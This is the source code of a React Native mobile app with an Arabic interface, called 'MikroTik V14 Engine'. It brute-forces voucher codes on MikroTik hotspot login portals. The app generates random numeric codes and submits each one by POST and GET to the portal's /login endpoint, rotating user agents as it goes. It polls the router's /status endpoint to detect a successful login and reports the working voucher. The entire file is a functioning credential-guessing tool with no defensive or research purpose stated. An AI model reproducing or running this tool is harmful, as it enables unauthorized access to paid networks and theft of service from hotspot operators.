import React, { useState, useRef, useEffect } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView } from 'react-native';
import AsyncStorage from '@react-native-async-storage/async-storage';

const STATUS_PATH = "/status?var=callBack";
const FRESH_UPTIME_SECONDS = 15;

export default function App() {
  const [url, setUrl] = useState('http://192.168.1.1/login');
  const [networkName, setNetworkName] = useState('default_net');
  const [prefix, setPrefix] = useState('');
  const [suffix, setSuffix] = useState('');
  const [digits, setDigits] = useState('4');
  const [attempts, setAttempts] = useState('1000');
  
  const [logs, setLogs] = useState('التطبيق جاهز (محرك V14)...');
  const [isRunning, setIsRunning] = useState(false);
  const [foundCard, setFoundCard] = useState('');
  const [progress, setProgress] = useState(0);
  
  const stopRef = useRef(false);
  const historyRef = useRef(new Set());

  useEffect(() => {
    loadHistory();
  }, []);

  const loadHistory = async () => {
    try {
      const saved = await AsyncStorage.getItem(`history_${networkName}`);
      if (saved) historyRef.current = new Set(JSON.parse(saved));
    } catch (e) {}
  };

  const saveHistory = async () => {
    try {
      await AsyncStorage.setItem(`history_${networkName}`, JSON.stringify(Array.from(historyRef.current)));
    } catch (e) {}
  };

  const cleanUrl = (raw) => {
    let u = raw.trim();
    if (!u.startsWith('http')) u = 'http://' + u;
    u = u.replace('/ilogin', '/login');
    return u.split('#')[0].split('?')[0].replace(/\/$/, '');
  };

  const parseUptime = (s) => {
    if (!s) return -1;
    const m = s.match(/^(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$/);
    if (!m) return -1;
    return (parseInt(m[1]||0) * 86400) + (parseInt(m[2]||0) * 3600) + (parseInt(m[3]||0) * 60) + parseInt(m[4]||0);
  };

  const getStatus = async (baseUrl, ua) => {
    try {
      const res = await fetch(baseUrl + STATUS_PATH, {
        headers: { 'User-Agent': ua, 'Accept': 'application/json' }
      });
      const text = await res.text();
      const s = text.indexOf('{'), e = text.lastIndexOf('}');
      if (s !== -1 && e > s) return JSON.parse(text.substring(s, e + 1));
      return null;
    } catch { return null; }
  };

  const generateVoucher = () => {
    const maxVal = Math.pow(10, parseInt(digits)) - 1;
    for (let i = 0; i < 50; i++) {
      const num = Math.floor(Math.random() * (maxVal + 1));
      const v = prefix + String(num).padStart(parseInt(digits), '0') + suffix;
      if (!historyRef.current.has(v)) {
        historyRef.current.add(v);
        saveHistory();
        return v;
      }
    }
    return null;
  };

  const tryLogin = async (voucher, baseUrl, ua) => {
    // 1. فحص الحالة قبل المحاولة
    const before = await getStatus(baseUrl, ua);
    const beforeActive = before && (before.logged_in === true || before.logged_in === 'true' || before.logged_in === '1');
    const beforeUptime = before ? parseUptime(String(before.uptime || '').trim()) : -1;

    // 2. إرسال طلب POST
    try {
      await fetch(baseUrl + '/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': ua, 'Referer': baseUrl + '/' },
        body: `username=${voucher}&password=&dst=${encodeURIComponent(baseUrl + '/')}`
      });
    } catch (e) {}

    // 3. الفحص السريع (مطابق لـ RAPID_CHECKS في بايثون)
    const checks = [0, 150, 400];
    for (let i = 0; i < checks.length; i++) {
      if (i > 0) await new Promise(r => setTimeout(r, checks[i] - checks[i-1]));
      const st = await getStatus(baseUrl, ua);
      if (!st) continue;

      const u = String(st.username || '').trim();
      const nowActive = st.logged_in === true || st.logged_in === 'true' || st.logged_in === '1';
      const nowUptime = parseUptime(String(st.uptime || '').trim());

      if (u && u === voucher) return { success: true, status: st };
      if (nowActive) {
        if (beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
        if (!beforeActive && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
      }
      if (nowActive && !beforeActive) return { success: true, status: st };
    }

    // 4. محاولة GET (مطابق للكود)
    try {
      await fetch(`${baseUrl}/login?username=${voucher}&password=&dst=${encodeURIComponent(baseUrl + '/')}`, {
        headers: { 'User-Agent': ua, 'Referer': baseUrl + '/' }
      });
    } catch(e) {}

    await new Promise(r => setTimeout(r, 400));
    const st2 = await getStatus(baseUrl, ua);
    if (st2) {
      const u2 = String(st2.username || '').trim();
      const nowUptime2 = parseUptime(String(st2.uptime || '').trim());
      if (u2 === voucher) return { success: true, status: st2 };
      if (beforeUptime > 30 && nowUptime2 >= 0 && nowUptime2 <= FRESH_UPTIME_SECONDS) return { success: true, status: st2 };
    }
    return { success: false, status: null };
  };

  const handleStart = async () => {
    setIsRunning(true);
    stopRef.current = false;
    setFoundCard('');
    setProgress(0);
    
    const baseUrl = cleanUrl(url);
    const count = parseInt(attempts) || 100;
    const UAs = ["Mozilla/5.0 (Linux; Android 10) Chrome/120.0", "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0)"];
    
    setLogs(`بدء التخمين على: ${baseUrl}\nالمحاولات: ${count}`);

    for (let i = 1; i <= count; i++) {
      if (stopRef.current) { setLogs(prev => prev + '\n⏹ تم الإيقاف.'); break; }
      
      const voucher = generateVoucher();
      if (!voucher) { setLogs('تم استنفاد كل الاحتمالات!'); break; }

      setLogs(`[${i}/${count}] جرب: ${voucher}`);
      setProgress(Math.round((i / count) * 100));

      const res = await tryLogin(voucher, baseUrl, UAs[Math.floor(Math.random() * UAs.length)]);

      if (res.success) {
        setFoundCard(voucher);
        setLogs(`🎉🎉🎉 نجحنا!\nالكرت: ${voucher}\nIP: ${res.status.ip || '-'}\nUptime: ${res.status.uptime || '-'}`);
        break;
      }
      await new Promise(r => setTimeout(r, 500)); // تأخير مطابق للكود
    }
    setIsRunning(false);
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik V14 Engine</Text>
        <Text style={styles.headerSub}>نسخة الأندرويد (JS Core)</Text>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>① إعدادات الشبكة</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="http://192.168.1.1/login" />
          <TextInput style={styles.input} value={networkName} onChangeText={setNetworkName} placeholder="اسم الشبكة (لحفظ المحاولات)" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نمط الكرت</Text>
          <TextInput style={styles.input} value={prefix} onChangeText={setPrefix} placeholder="البداية الثابتة" />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" />
          <TextInput style={styles.input} value={digits} onChangeText={setDigits} placeholder="عدد الأرقام" keyboardType="numeric" />
          <TextInput style={styles.input} value={attempts} onChangeText={setAttempts} placeholder="عدد المحاولات" keyboardType="numeric" />
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={handleStart} disabled={isRunning}>
            <Text style={styles.btnText}>▶ ابدأ</Text>
          </TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={() => { stopRef.current = true; setIsRunning(false); }} disabled={!isRunning}>
            <Text style={styles.btnText}>⏹ إيقاف</Text>
          </TouchableOpacity>
        </View>

        <View style={styles.progressBg}>
           <View style={[styles.progressFill, {width: `${progress}%`}]} />
        </View>

        {foundCard ? (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكرت الصحيح: {foundCard}</Text>
          </View>
        ) : null}

        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>
      </ScrollView>
    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10 },
  headerSub: { fontSize: 14, color: '#8892B0', textAlign: 'center', marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10 },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 5 },
  btnStart: { backgroundColor: '#00E676' },
  btnStop: { backgroundColor: '#FF1744' },
  btnText: { color: '#000', fontWeight: 'bold' },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, alignItems: 'center', marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold' },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 100 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13 },
});
